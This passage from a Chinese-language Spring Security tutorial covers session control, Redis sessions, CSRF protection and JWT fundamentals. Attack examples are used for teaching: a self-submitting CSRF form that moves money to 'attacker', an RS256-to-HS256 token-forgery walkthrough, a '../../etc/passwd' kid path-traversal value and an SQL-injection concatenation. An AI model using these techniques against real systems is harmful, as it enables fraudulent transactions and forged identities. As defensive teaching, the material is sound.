## 30. Session 并发控制

可限制一个账号最多 N 个会话，或显示设备列表并允许踢出。必须考虑集群中会话注册的一致性。

实例：设备列表的数据结构与“踢出”实现（Spring Session 版）。

```java
@Service
public class DeviceSessionService {
    private final FindByIndexNameSessionRepository<? extends Session> sessions;
    // Spring Session 提供"按用户名索引"查询: principalName 索引

    public List<DeviceInfo> listDevices(String username) {
        Map<String, ? extends Session> byUser =
                sessions.findByPrincipalName(username);
        return byUser.values().stream()
                .map(s -> new DeviceDeviceInfo(s.getId(),
                        (String) s.getAttribute("device"),
                        s.getLastAccessedTime()))
                .sorted(Comparator.comparingLong(DeviceInfo::lastAccessed).reversed())
                .toList();
    }

    public void kick(String username, String sessionIdToKick) {
        Session s = sessions.findById(sessionIdToKick);
        if (s != null && username.equals(s.getAttribute("principal"))) {
            sessions.deleteById(sessionIdToKick);     // 该设备下次请求 → 401
        }
    }
}
// 集群一致性(正文): findByPrincipalName 依赖 Redis 里的索引集合 —
// 单机 SessionRegistry 在多实例下各看各的 → "踢出"只对落在同实例的会话生效 ✗
// → 并发控制的注册表必须也共享(Redis Session 自带), 这是"必须考虑一致性"的落点
```

## 31. 注销

服务端删除/失效 Session，并清除 Cookie：

```http
Set-Cookie: __Host-SESSION=; Max-Age=0; Path=/; Secure; HttpOnly
```

清除时 Domain/Path 必须与原 Cookie 匹配。

实例：注销的双动作验证（“服务端失效”才是主杀）。

```bash
# ① 登录拿到 s1:
curl -c jar.txt -X POST localhost:8080/login -d '...'

# ② 注销(POST + CSRF Token, 104节纪律):
curl -b jar.txt -X POST localhost:8080/logout -H 'X-CSRF-TOKEN: ...'
# < Set-Cookie: SESSION=; Path=/; Max-Age=0      ← 动作A: 让浏览器删 Cookie

# ③ 拿旧 Cookie 再试(模拟"浏览器没删/攻击者已偷走"):
curl -b 'SESSION=s1...' localhost:8080/api/tasks
# HTTP/1.1 401                                      ← 动作B: 服务端 Redis 已删
# → 主杀是 B: 旧 ID 成废票 — A 只是清理浏览器侧的尸体
# 若只做 A 不做 B: 偷走 Cookie 的攻击者照样用(20节"不能只信浏览器删除"的孪生结论)
```

## 32. 单机 Session

保存在进程内存，简单快速；应用重启或请求切到另一实例会丢失。可用 sticky session，但故障转移和扩缩容体验较差。

实例：两实例 LB 的“登录丢失”现场（一分钟复现）。

```text
拓扑: nginx → app-1(8081) / app-2(8082) 轮询, Session 在各自 JVM 内存

① 请求1 登录 → 落在 app-1 → 会话存 app-1 内存
② 请求2 GET /api/tasks → 轮询到 app-2 → app-2 的内存里没有这个 SESSION
   → 401! ("我明明刚登录"的用户体验)
③ 配 sticky(nginx ip_hash) → 同 IP 恒定 app-1 → 功能恢复 ✓
④ 但: app-1 重启 → 内存清空 → 全员 401(发布=强制登出)
   且扩容/缩容时哈希重分布 → 一批用户掉线
→ 单机 Session 的适用边界: 单实例小工具; 任何"两实例"需求出现即到 33 节
```

## 33. 共享 Session

使用 Redis 等共享存储：

```text
App A ─┐
       ├→ Redis Session Store
App B ─┘
```

优点是多实例共享和集中注销；代价是网络依赖、序列化、TTL、安全与 Redis 可用性。

实例：接入 Redis Session 的最小改动 + “实例死亡会话存活”验证。

```xml
<dependency>
    <groupId>org.springframework.session</groupId>
    <artifactId>spring-session-data-redis</artifactId>
</dependency>
```

```yaml
spring:
  data:
    redis: { host: localhost, port: 6379 }
  session:
    store-type: redis          # Boot 自动配置 HttpSession 的 Redis 实现
    timeout: 30m
server:
  servlet:
    session:
      cookie:
        name: __Host-SESSION
        secure: true
        http-only: true
        same-site: lax
```

```bash
# 验证"实例死亡, 会话存活"(32节场景重跑):
① 登录(app-1) → kill app-1
② 下个请求轮询到 app-2 → 带 SESSION → app-2 从 Redis 恢复 → 200 ✓
redis-cli dbsize            # 会话仍在; 重启的是应用, 不是会话的家
# 集中注销红利: 30 节的踢设备=删一个 Redis key, 对所有实例立即生效
```

## 34. Session 失效策略

Redis 不可用时通常不能安全地把用户当已登录。应 fail-closed、返回可恢复错误，并保护 Redis/数据库不被重试风暴压垮。

实例：fail-closed 与 fail-open 的对照（安全系统的“断电默认”）。

```java
// fail-open(危险!):
try {
    session = redis.get(sessionId);
} catch (RedisDownException e) {
    return continueAsAuthenticated();   // ✗ "Redis 挂了就放行" — 攻击者只需打挂 Redis
}
// fail-closed(正确):
catch (RedisDownException e) {
    metrics.sessionStoreDown.increment();
    throw new ServiceUnavailableException("登录服务暂时不可用, 请稍后再试");  // 503
}
// 用户代价: Redis 故障期间全员不可用(可恢复: 重试/多副本/哨兵)
// 安全收益: 无法验证 = 拒绝 — "不能安全地当已登录"的代码形态

风暴保护(正文第二句): 全员 503 → 前端自动重试 → Redis 刚恢复就被打挂
→ 重试侧: 指数退避 + 熔断(Redis 连续失败 N 次 → 直接 503 一段时间)
→ 限流侧: /login 与受保护接口各自的并发上限 — 故障不级联成雪崩
```

---

# 五、Spring Security Session 实现

## 35. 依赖

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
```

实例：引入后一分钟内的三个默认行为（必须先知道的“出厂设置”）。

```bash
./mvnw spring-boot:run
# 启动日志: Using generated security password: 8e7c1f2a-...   ← ① 随机密码(开发默认)

curl -i localhost:8080/
# HTTP/1.1 302 Location: /login      ← ② 一切路径默认要认证(跳登录页)

curl -i -X POST localhost:8080/logout
# HTTP/1.1 403                        ← ③ CSRF 默认开启(POST 无 Token 被拒)
# 三个默认 = 第 36 节配置的起点: 出厂即"全拦截+表单登录+CSRF" —
# 我们做的不是"从零搭建", 是"按需求调整默认"
```

## 36. 基础 SecurityFilterChain

```java
@Bean
SecurityFilterChain sessionSecurity(HttpSecurity http) throws Exception {
    return http
        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/login", "/css/**").permitAll()
            .requestMatchers("/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .formLogin(Customizer.withDefaults())
        .logout(logout -> logout
            .logoutUrl("/logout")
            .invalidateHttpSession(true)
            .deleteCookies("SESSION"))
        .build();
}
```

Spring Security 负责认证过滤器、SecurityContext、Session Fixation 防护、CSRF 等默认能力。

实例：这套配置的"验收 curl 矩阵"（每条规则一个用例）。

```bash
# 公开路径:
curl -i localhost:8080/login            # 200(permitAll)
curl -i localhost:8080/css/app.css      # 200(permitAll)

# 受保护(未认证):
curl -i localhost:8080/api/tasks        # 302 → /login(anyRequest+formLogin)

# 已认证普通用户:
curl -b jar.txt localhost:8080/api/tasks        # 200
curl -b jar.txt -i localhost:8080/admin/stats   # 403(USER 没有 ADMIN)

# 已认证管理员:
curl -b adminJar.txt -i localhost:8080/admin/stats   # 200
# → 四组结果与四条配置一一对应; 新增一条 requestMatchers 就配一条 curl(136节回归测试的种子)
```

## 37. Authentication 架构

```text
AuthenticationFilter
→ AuthenticationManager
→ AuthenticationProvider
→ UserDetailsService + PasswordEncoder
→ Authentication
→ SecurityContext
→ SecurityContextRepository / Session
```

实例：把链路放进一次登录的异常传播（每层抛什么、谁接住）。

```text
一层一层的分工(带故障注入观察):
① UsernamePasswordAuthenticationFilter
   收表单 → 组装未认证 Authentication(只有名字密码)
② AuthenticationManager(ProviderManager)
   遍历 Provider 找支持 DaoAuthenticationProvider 的
③ DaoAuthenticationProvider
   调 ④: loadUserByUsername("alice")
   └─ 查无此人: UsernameNotFoundException
      → Provider 转为 BadCredentialsException(藏起"不存在", 11节!) 
        → ⑤ AuthenticationException 上抛
        → ⑥ Filter 捕获 → 跳 /login?error(不进 SecurityContext)
   └─ 查到: encoder.matches(password, hash)
      └─ true → 构建已认证 Authentication(authorities 来自 ④)
              → SecurityContextHolder.setContext(...)   ← ⑤成功版
              → SecurityContextRepository 保存(→ Session)   ← ⑥持久化
              → 成功 Handler 重定向

排障定位法: 异常在哪层被"翻译/吞掉", 决定你在哪层加日志:
  - 响应 401 但数据库明明有用户 → 在 ③ 加日志看 ④ 抛了什么
  - 登录成功但下一请求 401 → ⑥ 持久化/恢复环节(141节)
```

## 38. UserDetailsService

```java
@Service
class DatabaseUserDetailsService implements UserDetailsService {
    public UserDetails loadUserByUsername(String username) {
        UserAccount account = repository.findByUsername(username)
            .orElseThrow(() -> new UsernameNotFoundException("invalid credentials"));
        return User.withUsername(account.username())
            .password(account.passwordHash())
            .authorities(account.authorities())
            .disabled(!account.enabled())
            .build();
    }
}
```

不要把领域用户实体直接作为可序列化 Session 对象。

实例：这个接口被调用的时机与频率（“每登录一次查一次库”）。

```text
调用时机: 仅登录过程(37节链路的 ④) — 不是每请求!
后续请求: 走 Session 恢复(25节), 不再查库
→ 所以 loadUserByUsername 的查询成本只影响登录延迟, 
   权限变更后"旧 Session 里的旧权限"要用到下次登录才刷新(110节的伏笔)

"不返回领域实体"的落地(正文):
返回的 UserDetails 会进 SecurityContext → 进 Redis Session(26节序列化!)
→ 领域实体带懒加载/业务方法 → 序列化炸/体积大
→ 本例的 User.withUsername(...) 构建的 Spring User: 小、可序列化、只有安全字段
   (自定义 AppPrincipal(id+username+authorities) 是同样原则的自己版本)
```

## 39. Session Creation Policy

- ALWAYS：总是创建。
- IF_REQUIRED：需要时创建，Session 登录常用。
- NEVER：Security 不主动创建，但可使用已有 Session。
- STATELESS：不创建也不使用 Session 保存 SecurityContext。

JWT API 常用 STATELESS；但其他组件仍可能因 CSRF/请求缓存等创建 Session，必须测试实际行为。

实例：四种策略的“会话到底建没建”实验矩阵。

```bash
# 每种策略下: 匿名访问 /api/public → 检查响应有没有 Set-Cookie: SESSION

策略              响应 Set-Cookie?   Redis 里 sessions 数
ALWAYS            ✓(每个访客一个)     +1 每次匿名访问(浪费!)
IF_REQUIRED       ✗(匿名不需要)      0(登录时才建) ← Session 应用默认
NEVER             ✗                  0(但登录请求自带的会话仍可用)
STATELESS         ✗                  0(且已有 Session 也不用于安全上下文)

# "其他组件仍可能创建"的实证(正文警告, JWT 项目高频翻车):
# STATELESS + 默认 CSRF 开启时, 某些请求路径仍可能触发 HttpSession(如错误页/请求缓存):
# 验证方法: 访问后 redis-cli keys 'spring:session:*' | wc -l > 0 → 有组件在建会话!
# → 排查: 确认不需要的组件(csrf().disable 时/requestCache 关闭), 
#        "配置了 STATELESS" ≠ "进程里零会话" — 必须以观测为准(136节回归)
```

## 40. Session Fixation 策略

Spring Security 默认会保护会话固定。可选择 changeSessionId、migrateSession、newSession 等策略。通常保留现代默认，不要关闭。

实例：三种策略的“属性去留”对照。

```java
http.sessionManagement(s -> s
    .sessionFixation().changeSessionId());   // 显式声明默认(评审友好)

// 三种策略的差异(登录瞬间, 攻击者持有的旧 ID 都作废 ✓):
// changeSessionId: 同一个 HttpSession 换 ID, 会话属性全保留(含匿名期购物车!) — 现代 Servlet 标准做法
// migrateSession : 新建会话并拷贝必要属性(旧容器兼容用)
// newSession     : 全新会话, 属性不拷(最干净, 但匿名期数据丢)
// none()         : ✗ 28 节剧本重演 — 任何评审都该打回
```

## 41. 最大并发会话

```java
http.sessionManagement(session -> session
    .maximumSessions(1)
    .maxSessionsPreventsLogin(false));
```

分布式场景需共享 SessionRegistry/事件支持，具体配置依 Spring Security 和 Spring Session 版本。

实例：`maxSessionsPreventsLogin` 两个值的用户感受对照。

```text
场景: alice 已在 Chrome 登录, 又在 Firefox 尝试登录, maximumSessions(1)

maxSessionsPreventsLogin(false)(默认, "后来者踢前者"):
  Firefox 登录成功; Chrome 的会话被挤掉 → 下次操作 401(显示"您已在别处登录")
  产品语义: 单设备在线, 新设备优先(消费类 App 常见)

maxSessionsPreventsLogin(true)("先到先得"):
  Firefox 登录被拒: "该账号已在别处登录"
  产品语义: 防并发共享账号(会员账号防蹭)
  ⚠ 被滥用面: 攻击者拿到密码先登录 → 正主反而登不进(配 12 节告警观察)

多实例(正文): 判断"已有几个会话"要看全局 — 单机 SessionRegistry 各数各的 → 
  共享注册表(Spring Session 的 Redis 事件监听)或直接用 30 节设备列表自己控
```

## 42. Spring Session Redis

```xml
<dependency>
    <groupId>org.springframework.session</groupId>
    <artifactId>spring-session-data-redis</artifactId>
</dependency>
```

Boot 可自动将 HttpSession 存入 Redis。配置命名、Cookie 和序列化以目标版本文档为准。

实例：33 节配置的“进阶三件套”（命名/序列化/超时的实战版）。

```java
@EnableRedisHttpSession(maxInactiveIntervalInSeconds = 1800)   // 30m Idle
@Configuration
public class SessionConfig {

    // 自定义 Redis key 前缀与命名空间(多应用共库时隔离):
    @Bean
    public RedisSerializer<Object> springSessionDefaultRedisSerializer() {
        // JSON 序列化替代 JDK 序列化:
        // ① 跨版本部署安全(148节: JDK 序列化改类结构即炸)
        // ② 可读(排障时 hgetall 能看懂)
        GenericJackson2JsonRedisSerializer s =
                new GenericJackson2JsonRedisSerializer();
        return s;
    }
    // Cookie 侧(server.servlet.session.cookie.* 或 ServletCustomizer):
    // __Host-SESSION + Secure + HttpOnly + SameSite=Lax(14节全家桶)
}
// 版本注意(正文): spring-session 3.x 的属性名/自动配置与 2.x 有差异 —
// 以所用 Boot 版本文档为准; 迁移时重点核对 key 前缀(旧会话能否兼容)
```

## 43. 自定义 JSON 登录

REST 登录不能只在 Controller 验证密码后随便写 Session。应使用 AuthenticationManager，并通过 SecurityContextRepository 持久化认证，或配置官方认证 Filter。现代 Spring Security 对显式保存 SecurityContext 有明确要求，按版本官方方式实现。

实例：正确版 JSON 登录（对照两行“随手版”的反面）。

```java
// ✗ 反面(两行埋三个坑):
@PostMapping("/api/auth/login")
public void login(@RequestBody LoginReq req, HttpSession session) {
    if (service.check(req.username(), req.password()))
        session.setAttribute("user", req.username());   // 坑① 绕过 AuthenticationManager(无策略/事件/审计)
}                                                        // 坑② 不写 SecurityContext(后续过滤器不认)
                                                         // 坑③ Session Fixation 防护没触发(ID没换!)

// ✓ 正确版(核心三步, Spring Security 6 风格):
@RestController
public class JsonLoginController {
    private final AuthenticationManager authenticationManager;
    private final SecurityContextRepository contextRepository;   // HttpSessionSecurityContextRepository

    @PostMapping("/api/auth/login")
    public ResponseEntity<Void> login(@RequestBody LoginReq req,
                                      HttpServletRequest request, HttpServletResponse response) {
        // ① 用官方链路认证(密码策略/异常翻译/审计全继承):
        Authentication auth = authenticationManager.authenticate(
                new UsernamePasswordAuthenticationToken(req.username(), req.password()));

        // ② 显式持久化 SecurityContext(现代 SS 的明确要求 — "6 的写法"):
        SecurityContextHolder.getContext().setAuthentication(auth);
        SecurityContextRepository repo = new HttpSessionSecurityContextRepository();
        repo.saveContext(SecurityContextHolder.getContext(), request, response);
        // save 过程在新建的会话上 → Session ID 是全新的(Fixation 防护达成)

        return ResponseEntity.noContent()
                .header(HttpHeaders.SET_COOKIE, sessionCookieHeader(request)).build();
    }
}
// 每一步的"为什么"都在 37 节链路里 — 这就是"不能随便写"的含义
```

---

# 六、CSRF

## 44. CSRF 原理

浏览器会自动携带目标站点 Cookie。攻击站点可诱导浏览器向已登录网站发送修改请求：

```text
受害者已登录 bank.example
→ 访问 evil.example
→ 恶意页面 POST bank.example/transfer
→ 浏览器自动携带 bank Cookie
```

实例：完整攻击电文（受害者视角的 HTTP 日志）。

```html
<!-- evil.example/free-iphone.html(本地实验环境) -->
<h1>恭喜获得 iPhone, 点击领取</h1>
<form action="http://localhost:8080/api/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('f').submit();</script>
<!-- 自动提交: 受害者只看到页面一闪 -->
```

```text
bank 侧收到的请求(关键在请求头):
POST /api/transfer HTTP/1.1
Host: localhost:8080
Cookie: SESSION=7fA3x9...        ← 浏览器"善意"带上(对 bank 域的 Cookie 规则)
Origin: http://evil.example       ← 唯一的"犯罪痕迹"(部分请求可查)
to=attacker&amount=10000

服务器视角: 一个带着合法会话的合法请求 — 认证完全通过!
→ 转账执行 ✗
→ 问题的本质: 服务器无法区分"用户发起"与"浏览器被诱导" — 
   因为凭据(Cookie)的携带根本不需要用户参与(15节"借用"机制)
```

## 45. CSRF Token

服务器要求攻击站点无法获知的 Token：

```http
X-CSRF-TOKEN: random-value
```

浏览器同源页面可读取/提交，跨站攻击者受同源策略限制。

实例：Token 的完整生命周期（发放→携带→校验）。

```text
① 发放: 登录后页面渲染时, 服务端在表单埋一个隐藏域:
   <input type="hidden" name="_csrf" value="4a8c...">     ← 每会话一个随机值
   (SPA: GET /api/csrf 或 Cookie CSRF-TOKEN=4a8c... 非 HttpOnly, JS 可读)

② 携带: 同源页面 JS 读到 Token → 放进 Header:
   X-CSRF-TOKEN: 4a8c...                                   ← 自定义头需 JS 主动设置

③ 校验: 服务器比对 Session 里存的与 Header 里送的:
   匹配 → 请求通过
   缺失/不匹配 → 403

攻击者为何拿不到(机制核心):
evil.example 的 JS 想 fetch 读 bank 页面的 Token? → 跨源读取被同源策略挡 ✗
evil 页面能自动带 Cookie(44节), 但不能自动带"只有同源 JS 才知道的值"
→ CSRF Token = "证明请求来自我们的页面" 的证据 — Cookie 只能证明"来自用户的浏览器"
```

## 46. SameSite 不是唯一防线

SameSite 能阻止很多跨站 Cookie 请求，但浏览器兼容、同站子域攻击、特殊导航和业务需求意味着仍应根据框架建议保留 CSRF Token。

实例：四个"绕过 SameSite”的现实缝隙（对应正文四个词）。

```text
缝隙① 浏览器兼容: 旧浏览器/旧 WebView 不认识 SameSite → 按无属性处理(=None 行为)
缝隙② 同站子域: a.example.com 的攻击页发往 b.example.com
   → SameSite 判定"同站"(站点=注册域 eTLD+1) → Cookie 照发 ✗
   (子域被攻破的场景在 18 节已埋伏笔)
缝隙③ 特殊导航: Lax 允许顶级 GET 导航带 Cookie → 
   GET /api/transfer?amount=... 若接口误用 GET 改状态 → 防线失效(104 节纪律的反向理由)
缝隙④ 业务需求: 跨站嵌入(支付回调/第三方 iframe)被迫 SameSite=None
   → 回到无 SameSite 世界
→ 结论: SameSite=Lax 是"宽护城河", Token 是"城门锁" — 河再宽也不拆锁
```

## 47. Spring Security CSRF

Servlet Web 应用默认开启。HTML 表单模板可自动加入 Token；SPA 可通过 Cookie/端点获取 Token，再放到 Header。

实例：SPA 场景的 Cookie-based CSRF 配置（前后端分离标准姿势）。

```java
@Bean
SecurityFilterChain spaSecurity(HttpSecurity http) throws Exception {
    return http
        .csrf(csrf -> csrf
            // Token 放非 HttpOnly Cookie: JS 能读(要放进 Header), 但 HttpOnly 凭据仍受保护
            .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            .csrfTokenRequestHandler(new CsrfTokenRequestAttributeHandler()))
        // 注: 新版对 BREACH 防护(XOR)有推荐 handler 写法, 按版本文档微调
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .formLogin(f -> f.successHandler(jsonOk()))
        .build();
}
```

```bash
# SPA 的完整交互(与 45 节三步对应):
# ① 前端首次 GET → 响应 Set-Cookie: XSRF-TOKEN=4a8c...(非HttpOnly)
# ② JS: document.cookie 里取 XSRF-TOKEN
# ③ 后续修改请求:
curl -i -X POST localhost:8080/api/tasks \
     -H 'Cookie: SESSION=...; XSRF-TOKEN=4a8c...' \
     -H 'X-XSRF-TOKEN: 4a8c...'        ← 双写(Cookie 带一份+Header 带一份, 服务端比对)
# HTTP/1.1 200
# 攻击页(44节)重放: 能带 Cookie, 带不出 X-XSRF-TOKEN 头 → 403 ✓
```

## 48. 何时可关闭

只有确认接口不依赖浏览器自动携带的认证凭据，使用 Authorization Bearer Header，并且无 Cookie/Basic/mTLS 浏览器自动认证路径时才考虑关闭。

“接口返回 JSON”不是关闭理由。

实例：一个“能不能关”的判定清单（每项必须可证明）。

```text
候选: /api/** 全部关闭 CSRF? 逐项自问:
□ 认证只有 Authorization Bearer Header?
  → grep 服务端 SecurityFilterChain: 无 httpBasic/无 formLogin/无 Cookie 认证过滤器 ✓
□ 浏览器没有自动携带路径?
  → 无 Cookie 认证(检查自己/网关有没有塞 SSO Cookie) ✓
□ Basic/mTLS 客户端证书不存在? ✓
□ 未来不会加 Cookie 模式?(产品 roadmap 确认) ✓
→ 四项全 ✓ → http.csrf(CsrfConfigurer::disable) 成立

反面案例(高频):
"我们是 REST API 所以关了 CSRF" + 半年后加了 SSO Cookie 网关 
→ Cookie 自动携带回来了, CSRF 防护却没回来 — 44 节剧本重新可用
→ 所以 136 节的回归测试要把"任何 Cookie 认证组件出现"与"csrf 开启"绑定断言
```

## 49. 登录和注销 CSRF

登录 CSRF 可让受害者登录攻击者账号，产生数据混淆；注销 CSRF 可强制退出。框架通常保护 POST 登录/注销流程，应保留正确语义。

实例：登录 CSRF 的“低危但真实”剧本。

```text
攻击(无需受害者任何凭据):
① 攻击者用自己账号正常登录 → 拿到带合法 CSRF Token 的会话? 
   更简单的版本: 构造自动提交表单(带攻击者已知的 token+会话) 到 /login
② 受害者访问恶意页 → 表单以攻击者凭据提交登录
③ 受害者的浏览器现在"登录在攻击者账号"上
④ 受害者不疑有诈, 开始用: 绑定自己的邮箱? 存浏览记录/搜索历史/信用卡地址?
   → 敏感数据全部写进攻击者的账户 — 数据混淆攻击的变现路径
⑤ 注销 CSRF 同族: 恶意页反复发 /logout → 受害者会话被强杀(可用性攻击)

→ 防护与普通 CSRF 同一套(Token), Spring 默认对 POST /login /logout 同样校验
   保留它 — 不要在"放行 /login"时顺手放过了 CSRF(csrf().ignoringRequestMatchers("/login") 
   要有特别的理由并记录)
```

---

# 七、JWT 基础

## 50. JWT 是格式，不是完整认证方案

JWT（JSON Web Token）是一种紧凑声明载体。它可以用作 OAuth Access Token、ID Token 或自定义令牌，但自身不规定登录、刷新、注销和存储。

实例：一个 JWT 在三种岗位上的样子（同一种格式，三套语义）。

```text
同一个三段式结构 eyJhbGciOi... 的三种用法:

岗位① 自定义登录令牌(本教程第 9 章的主角):
  签发: POST /api/auth/login 响应体里
  验证: 自己的 Resource Server 验签名+claims
  配套: 自己设计 refresh/撤销(第10章全章为此存在)

岗位② OAuth Access Token:
  签发: 授权服务器(如 auth.example.com)授权码流程的产物
  验证: 任何信任该 iss 的资源服务器
  配套: scope/consent/refresh 由 OAuth 协议定义(85节)

岗位③ OIDC ID Token:
  签发: 认证服务器(含 nonce/认证时间等身份声明)
  消费: 客户端应用验证(不是给业务 API 用的! 66节类型分离)

→ "JWT 修行清单"只有一项格式知识(51-57节), 
   剩下 80% 的内容是"围绕它你得自己建什么" — 本教程剩余篇幅的地图
```

## 51. 三段结构

```text
base64url(header).base64url(payload).base64url(signature)
```

示意：

```json
{"alg":"RS256","typ":"JWT","kid":"key-2026-01"}
```

```json
{
  "iss":"https://auth.example.com",
  "sub":"user-42",
  "aud":"task-api",
  "exp":1786503600,
  "iat":1786500000,
  "jti":"random-id",
  "scope":"task.read task.write"
}
```

实例：用 shell 手工拆解一个真实 JWT（格式感的最佳建立方式）。

```bash
TOKEN="eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImtleS0yMDI2LTAxIn0.eyJpc3MiOiJodHRwczovL2F1dGguZXhhbXBsZS5jb20iLCJzdWIiOiJ1c2VyLTQyIiwiYXVkIjoidGFzay1hcGkiLCJleHAiOjE3ODY1MDM2MDB9.c2lnbmF0dXJl"

# 按点拆三段:
echo $TOKEN | tr '.' '\n'
# eyJhbGciOi...（header）
# eyJpc3MiOi...（payload）
# c2lnbmF0dXJl（signature）

# 解码第一段(base64url 需补齐 padding):
echo 'eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImtleS0yMDI2LTAxIn0==' | base64 -d
# {"alg":"RS256","typ":"JWT","kid":"key-2026-01"}

# 解码第二段:
echo 'eyJpc3MiOi...' | base64 -d
# {"iss":"https://auth.example.com","sub":"user-42","aud":"task-api","exp":1786503600}
# (可用: jwt.io 网页版做同样的事 — 但敏感 Token 别贴公开工具, 本地 shell 即可)
```

## 52. Base64Url 不是加密

Header 和 Payload 任何人都能解码。不要放密码、私钥、身份证、敏感业务数据。签名只保证完整性和签发者身份，不提供保密。

需要加密是 JWE 范畴，复杂度明显增加；很多场景应使用 opaque token 或只传最少声明。

实例：把“不是加密”变成一次亲眼所见 + 反面清单。

```bash
# 上一节你刚做的事 = 攻击者也能做的事: 拿到 Token 的任何人:
#   ① 无需密钥 ② 无需网络 ③ 一条 base64 -d
# → payload 是"明信片", 不是"信封"

# 反面清单(真实事故中的 payload 内容 — 全部裸奔):
✗ {"idCard":"110101199001011234"}          身份证
✗ {"phone":"13800138000","balance":94210}   手机号+余额
✗ {"internal:":{"debugKey":"sk-..."}}       内部密钥
✗ 权限快照过全: {"roles":[全部20个角色]}      权限信息暴露面
# ✓ 正确姿态: sub/iss/aud/exp + 最小 scope — 需要详细资料走 /api/me 查询
```

## 53. JWS 签名

签发者对 Header + Payload 签名，资源服务器使用共享密钥或公钥验证。篡改任一声明都会导致签名不匹配。

实例：篡改实验（改一个字符，验证即失败）。

```bash
# 原始 Token 验证通过:
curl -i -H "Authorization: Bearer $TOKEN" localhost:8080/api/tasks
# 200

# 篡改 payload: 把 sub=user-42 改成 user-1(管理员) — 解码→改→重新编码:
# echo "$NEW_PAYLOAD_B64.$OLD_SIG" → /api/tasks
curl -i -H "Authorization: Bearer $TAMPERED" localhost:8080/api/tasks
# 401 invalid_token: "Signed JWT rejected: Signature verification failed"
# ← 签名是对"原始两段"算的; 你改了 payload, 第三段(旧签名)不再匹配 → 拒绝
# 这就是"完整性保证"的全部含义: 防篡改, 不防阅读(52节)
```

## 54. 对称算法

HMAC（如 HS256）签发和验证使用同一秘密。所有验证方都能签发 Token，适合单一信任边界，密钥必须足够随机且保密。

实例：HS256 的“一把钥匙两家用”与它的边界。

```java
// 教学签发(nimbus-jose-jwt):
byte[] secret = hmacSecretFromKms();               // ≥256位, 随机, 来自秘密管理
JWSHeader header = new JWSHeader.Builder(JWSAlgorithm.HS256).build();
JWTClaimsSet claims = new JWTClaimsSet.Builder()
        .issuer("https://auth.example.com").subject("user-42")
        .audience("task-api")
        .expirationTime(Date.from(Instant.now().plus(5, ChronoUnit.MINUTES)))
        .build();
SignedJWT jwt = new SignedJWT(header, claims);
jwt.sign(new MACSigner(secret));
String token = jwt.serialize();
```

```text
HS256 的信任模型问题(正文"所有验证方都能签发"):
场景: 5 个微服务共享同一个 HS256 secret 验证 Token
     → 任何一个服务被攻破 → 攻击者拿到 secret → 可以伪造"任何用户"的合法 Token
     → 5 个服务 = 5 个等权签发者, 攻击面 ×5
适用: 单体/单一团队(一个信任边界); 微服务场景 → 55 节
```

## 55. 非对称算法

RSA/ECDSA/EdDSA 等使用私钥签发、公钥验证。资源服务器只持公钥，不能伪造 Token，更适合多服务和集中认证服务器。

实例：私钥签发 + JWKS 公钥发布的完整教学链。

```java
// 认证服务器侧(签发 — 私钥不出门):
RSAKey jwk = new RSAKeyGenerator(2048).keyID("key-2026-01").generate();
SignedJWT jwt = new SignedJWT(
        new JWSHeader.Builder(JWSAlgorithm.RS256).keyID(jwk.getKeyID()).build(),
        claims);
jwt.sign(new RSASSASigner(jwk.toPrivateKey()));      // 私钥仅在认证服务
String token = jwt.serialize();

// /oauth2/jwks 端点发布公钥(JWK Set):
// {"keys":[{"kty":"RSA","kid":"key-2026-01","n":"...公钥模数...","e":"AQAB"}]}
```

```java
// 资源服务器侧(验证 — 只有公钥):
RemoteJWKSet jwkSet = new RemoteJWKSet(
        new URL("https://auth.example.com/oauth2/jwks"));   // 缓存+按 kid 选择(97节)
SignedJWT parsed = SignedJWT.parse(token);
JWK key = jwkSet.get(new JWKSetCache(), () -> {}).getKeyByKeyId(
        parsed.getHeader().getKeyID());
parsed.verify(new RSASSAVerifier(key.toRSAKey().toPublicKey()));
// 资源服务器被攻破 → 只有公钥 → 伪造不了 Token(只能"验", 不能"签")
// → 10 个资源服务器也只有 1 个真签发者 — 信任边界收敛到认证服务一家
```

## 56. alg 混淆

验证端必须固定允许算法，不信任 Token Header 自行决定安全策略。拒绝 `none` 和不在白名单中的算法，避免把公钥误当 HMAC 密钥等混淆攻击。

实例：经典攻击剧本（把 RS256 偷换成 HS256）。

```text
== 算法混淆攻击(2010s 真实 CVE 家族) ==
前提: 服务用 RS256; 验证库"信任 Header 里的 alg"(反面实现)
攻击:
① 攻击者拿到公钥(公开的, JWKS 谁都能下)
② 伪造 Token: header={"alg":"HS256"} payload={sub:admin...}
   并用【公钥字符串当 HMAC 密钥】签名
③ 发给服务器; 反面实现读 header → "哦, HS256" → 用公钥做 HMAC 验证 → 通过!
   → 攻击者没有私钥却签出了"合法"Token ✗

== 正确防线(本节正文的三条) ==
① 固定算法: 验证配置写死 RS256(或白名单) — header 说什么不重要
   // Nimbus: ConfigurableJWTProcessor + JWSVerificationKeySelector(JWSAlgorithm.RS256,...)
② 拒绝 none: alg=none 意味着"无签名" — 白名单机制天然拒绝
③ 公钥/私钥分角色: 验证代码只接受"公钥+非对称算法"路径, HMAC 分支根本不存在
→ 一句话: Header 是"请求"不是"指示" — 安全策略只认服务器自己的白名单
```

## 57. kid

Key ID 用于选择验证密钥。必须把 kid 当不可信输入，只在可信 JWK 集合中查找，不能拼文件路径或 SQL。

实例：kid 的正确用法与两个注入面。

```text
正常流程: token header {"kid":"key-2026-01"} → 在 JWKS 里按 kid 查到对应公钥 → 验证

✗ 注入面① 文件路径拼接(反面实现):
   key = loadKey("/keys/" + token.getHeader().getKid() + ".pem")
   kid 攻击值: "../../etc/passwd" 或空/超长 → 路径穿越/DoS
✗ 注入面② SQL 拼接:
   SELECT key FROM keys WHERE kid = '" + kid + "'          → 经典 SQL 注入

✓ 正确实现: kid 只是一个"字典键":
   JWK matched = jwkSet.getKeyByKeyId(kid);        // 查不到 → null → 拒绝(401)
   if (matched == null) throw new InvalidTokenException("unknown kid");
   // 白名单语义: JWKS 里有什么才能用什么; kid 是完全不可信输入(正文红线)
